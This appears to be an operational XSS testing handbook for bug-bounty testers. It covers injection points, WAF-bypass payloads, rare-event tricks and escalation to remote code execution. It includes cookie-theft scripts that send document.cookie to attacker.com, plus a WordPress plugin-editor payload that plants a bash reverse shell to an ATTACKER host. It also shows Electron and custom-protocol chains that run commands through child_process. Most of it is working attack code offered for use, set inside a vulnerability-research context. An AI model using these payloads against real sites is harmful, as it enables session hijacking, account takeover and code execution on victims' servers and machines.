> The short table entries "XSS → RCE" and "custom protocol → RCE" are searched by title. The English attachment / polyglot encyclopedia has been cut; the rare events and the privileged context are still kept.
> **The payloads below are only accelerators, not a checklist.** Pick them and mutate them on site according to the context; encodings / events / tags that are not on the table still work. It is forbidden to only cycle through the few collected in this section.

## Part 1, Original Knowledge Base

# XSS Testing Handbook

## XSS Type Determination

| Type | Characteristic |
|------|------|
| Stored | the payload is stored in the database and is triggered when someone else visits |
| Reflected | the payload is in a URL parameter and the victim has to be lured into clicking it |
| DOM | handled purely in the front end, without going through the server |

Once it is fully exploited, grade it with `vuln-report-format`; do not inflate the severity because it is stored / reflected / DOM.

---

## Common Injection Points

```
Search box → search results page
Comment / message board area
Profile (nickname, signature, bio)
File name (displayed after upload)
404 / error pages (displaying URL parameters)
Notification message content
Customer service chat
Rich text editor
README, Wiki, issues, MR descriptions on Git / documentation sites (test both the web page and the desktop client, see §8 XSS→RCE)
Desktop client custom protocols (the scheme parameter carries url / open / openUrl / webview, see §8 custom protocol→RCE)
Return parameters backUrl / returnUrl / redirect / next (javascript: or javascript%3A + document.write(document.cookie))
Rich text / BBCode / wiki (when `[p]` `[[p]]` `[div]` are converted to HTML the attributes carry over; if the page has Layui/animate.css, hang an existing animation class + onanimationstart)
```

---

## Basic Payloads

```html
<!-- basic verification -->
<script>alert(1)</script>
<script>alert(document.domain)</script>

<!-- no script tag -->
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">
<details open ontoggle=alert(1)>

<!-- attribute injection (closing the attribute)-->
" onmouseover="alert(1)
' onmouseover='alert(1)
"><img src=x onerror=alert(1)>
```

---

## WAF Bypass Payloads

```html
<!-- letter case -->
<ScRiPt>alert(1)</ScRiPt>
<IMG SRC=X ONERROR=alert(1)>

<!-- event diversity -->
<body onpageshow=alert(1)>
<input autofocus onfocus=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>

<!-- rare automatic event: use it when onerror/onload are stripped. It also hangs on unknown tags. In the inline scope cookie is document.cookie -->
<c2xh oncontentvisibilityautostatechange=a=alert,a(cookie) style=display:block;content-visibility:auto>
<!-- when the unknown tag is stripped switch to input; content-visibility:auto is enough, display:block is not needed -->
<input style=content-visibility:auto oncontentvisibilityautostatechange="alert(1)">
<!-- Popover: use this one when style is stripped. You have to click the button. In the inline scope URL is document.URL -->
<button popovertarget=x>Click me</button><c2xl onbeforetoggle=a=alert,a(URL) popover id=x>Go</c2xl>

<!-- encoding -->
<img src=x onerror="&#97;&#108;&#101;&#114;&#116;(1)">
<a href="javascript:\u0061lert(1)">click</a>

<!-- comment splitting -->
<scr<!--comment-->ipt>alert(1)</scr<!--comment-->ipt>

<!-- using backticks -->
<img src=`x` onerror=alert(1)>
```

---

## Cookie Theft Payloads

```html
<!-- send the cookie to the attacker's server -->
<script>
new Image().src="https://attacker.com/steal?c="+encodeURIComponent(document.cookie)
</script>

<!-- fetch version (more reliable) -->
<script>
fetch("https://attacker.com/steal",{method:"POST",body:document.cookie})
</script>

<!-- SRC verification (no real receiver is needed, dnslog is enough)-->
<script>
document.write('<img src="http://'+document.cookie.split(';')[0].split('=')[1]+'.your-dnslog.cn">')
</script>
```

---

## DOM XSS Hunting

```javascript
// search for the dangerous sinks
search_in_sources("innerHTML")
search_in_sources("document.write")
search_in_sources("eval(")
search_in_sources("location.hash")
search_in_sources("location.search")

// common DOM XSS sources
document.location.hash    // the content after #
document.location.search  // the parameters after ?
document.referrer
window.name
postMessage
```

---

## XSS Proof Method (Required by SRC)

For an SRC submission, **using alert(1) to prove the impact is forbidden**; use instead:

```javascript
// prove that the cookie can be read
alert(document.cookie)
// in an inline event it can be written as a=alert,a(cookie) or a=alert,a(URL) (the scope is document.cookie / document.URL)

// prove that the token (localStorage) can be read
alert(localStorage.getItem('token') || sessionStorage.getItem('token'))

// prove the domain (proves it is not self-xss)
alert(document.domain)
```

---

### Rare Events + Inline Scope (when onerror/onload are blocked)

The tag name is arbitrary (unknown elements such as `c2xh` / `c2xl` can carry it too). The scope of the inline event reaches `document`: `cookie` = `document.cookie`, `URL` = `document.URL`. When `document` / `alert(1)` is blocked, use `a=alert,a(cookie)` or `a=alert,a(URL)`.

No click needed (while `style` is still there):

```html
<c2xh oncontentvisibilityautostatechange=a=alert,a(cookie) style=display:block;content-visibility:auto>
<input style=content-visibility:auto oncontentvisibilityautostatechange="alert(1)">
```

If the unknown tag is stripped, switch to `input` / `p` (or another allowlisted tag). On `input` you usually only need `content-visibility:auto`, there is no need to write `display:block` again. If `alert(1)` passes, use it first; if it is blocked, switch to `a=alert,a(cookie)`.

If rich text / BBCode / wiki converts `[p]`, `[[p]]`, `[div]` into the corresponding HTML and carries the attributes over as they are, hang it directly on an allowed tag:

```
[[p oncontentvisibilityautostatechange=alert(1) style=content-visibility:auto][/p]]
[div onmousemove=eval.call`${'al\x65rt(1)'}` style=position:fixed;top:0;left:0;width:100%;height:100%;z-index:9999][/div]
```

`onmousemove` needs a click / mouse movement; `position:fixed` covering the screen is there so that it fires as soon as the mouse moves. `eval.call\`...\`` is a tagged template calling `eval`; `\x65` is `e`, which avoids the literal `alert`. If an automatic event passes, do not use this one.

When `onerror`/`onload` are stripped and the automatic events do not fire, switch to a pointer event and enlarge the element so that it fires as soon as the mouse enters it (usually URL encoded):

```
<svg%20id%3dmySvg%20onpointerenter%3da=alert,a(cookie)%20width%3d10000%20height%3d10000></svg>%2F%2F
```

Decoded it is `<svg id=mySvg onpointerenter=a=alert,a(cookie) width=10000 height=10000></svg>//`. The trailing `//` comments out the leftover after the injection point. False positives: the mouse was not moved into this oversized svg; the tag / event was stripped.

When the page already pulls in a ready-made animation library such as Layui / animate.css, hang the class from the library and use `onanimationstart` to fire automatically; there is no need to write `@keyframes` yourself:

```
[div class=layui-anim-up onanimationstart=javascript:alert(1)][/div]
```

When you write `javascript:alert(1)` in an event handler, `javascript:` is a JS label, and the `alert(1)` after it still runs; it is not a URL scheme. False positives: the page has no such CSS; the class / event was stripped; the animation did not play.

False positives: only the tag name was swapped and the attributes were stripped; the output is plain text; the mouse was not moved; `style` was stripped and only a small block is left so the hover has to be precise; CSP forbids `eval`. The "Life: face" style text earlier is only body text, not part of the payload.

When `style` / `content-visibility` are stripped, switch to Popover; you have to click the button. `popovertarget` matches the `id`, and `onbeforetoggle` fires before the popup opens:

```html
<button popovertarget=x>Click me</button><c2xl onbeforetoggle=a=alert,a(URL) popover id=x>Go</c2xl>
```

Chrome / Edge first. This API often does not work in Firefox and Safari; switch to another event, this one is not dead. The Popover one is not fully exploited if the button was not clicked.

## 8. XSS → RCE / Custom Protocol (the short table points here)

### XSS → RCE (privileged context, an upgrade of the same chain as stealing the cookie above)

After a stored / reflected XSS is fully exploited, or after Electron itself pulls an off-site page into a privileged window, the question is: **whose process does this JS run in**. In a web page it is only a session; it is RCE only when it lands where it can write plugins or call the native bridge. The entries below are of the same kind, not mutually exclusive.

**Web backend (WordPress and the like)**: an admin session + an editor that can modify plugins / themes. Hello Dolly is just a ready-made file; the other writable entry points work the same way.

```javascript
p = '/wp-admin/plugin-editor.php?';
q = 'file=hello.php';
s = '<?=`bash -i >& /dev/tcp/ATTACKER/4444 0>&1`;?>';
a = new XMLHttpRequest();
a.open('GET', p+q, 0); a.send();
$ = '_wpnonce=' + /nonce" value="([^"]*?)"/.exec(a.responseText)[1] +
    '&newcontent=' + encodeURIComponent(s) + '&action=update&' + q;
b = new XMLHttpRequest();
b.open('POST', p+q, 1);
b.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
b.send($);
b.onreadystatechange = function(){ if(this.readyState==4) fetch('/wp-content/plugins/hello.php'); }
```

**Desktop client (CEF / Electron / enterprise Git GUI)**: with a node bridge / `nodeIntegration` / `enableRemoteModule` / exposed `Buffer`·`require`·`child_process`, the JS in the page runs inside the local process. Pick the payload on site (auto redirect, external link, event, remote page), **do not blindly copy one kind of gadget**. If the sandbox is dead → keep hitting the web page as ordinary stored XSS, do not declare this one dead.

Delivery 1 (stored XSS): the HTML stored in the README, issues and comments is rendered as a web page by the client. If the member / invitation endpoint only accepts a numeric `user_id`, just pull people in incrementally (that is the sequential ID + bulk write already described in `idor-test.md`). If the other party's clone list is not isolated, your repo shows up in their client and opening the README triggers it. Pulling people in is not the body of the vulnerability; the body is still that the client renders the HTML as a privileged XSS.

### Custom Protocol → RCE (the short table points here)

Delivery 2 (custom protocol, no stored XSS needed first): the client registered its own scheme. On macOS look at `CFBundleURLSchemes` in `Info.plist`; on Windows look at the protocol written at install time, and in the packaged JS search for `setAsDefaultProtocolClient` / `open-url` / `second-instance`. When `url`, `urlType`, `open`, `openUrl`, `webview` appear in the protocol parameters, try to stuff an off-site address in. Two common shapes (the field names follow the site, do not copy blindly):

- JSON: `scheme://app/open?params={"url":"http://attacker","urlType":1}`
- Flat: `scheme://openUrl?url=http://attacker/exp.html`

Opening it from the browser address bar or any `href`, the system asks "do you want to open this application" — one click from the victim counts as reasonable interaction, no man in the middle is needed.

The attack page probes the bridge first, then pops the calculator. Do not stop just because of Electron 18+ or the absence of `remote`. The order is: `typeof process` → `typeof require` (only trust it when `require.toString()` contains `native`) → `window.require` → if there is none, then look at the preload bridge / `window.electron.ipcRenderer`. If `require` can call `child_process` directly, use it; only old windows go the other way:

```
const {remote} = require('electron');
remote.require('child_process').exec('open -a Calculator');
```

On Windows replace the command with `calc`. If the preload only exposes `ipcRenderer` and cannot run a command → this bridge is not fully exploited; do not write it up as RCE.

Count it as a hit when: the calculator pops up on the local machine / your specified harmless command is executed. If there is only an alert in the browser, the client does not render it, only a "open application" prompt appears without loading the off-site page, or it navigated but did not execute → stop at the invocation / stored XSS, do not write it up as RCE. If the protocol only opens your own domain and neither `require` nor `remote` is present → this delivery ends here; switch to delivery 1 or the web page.
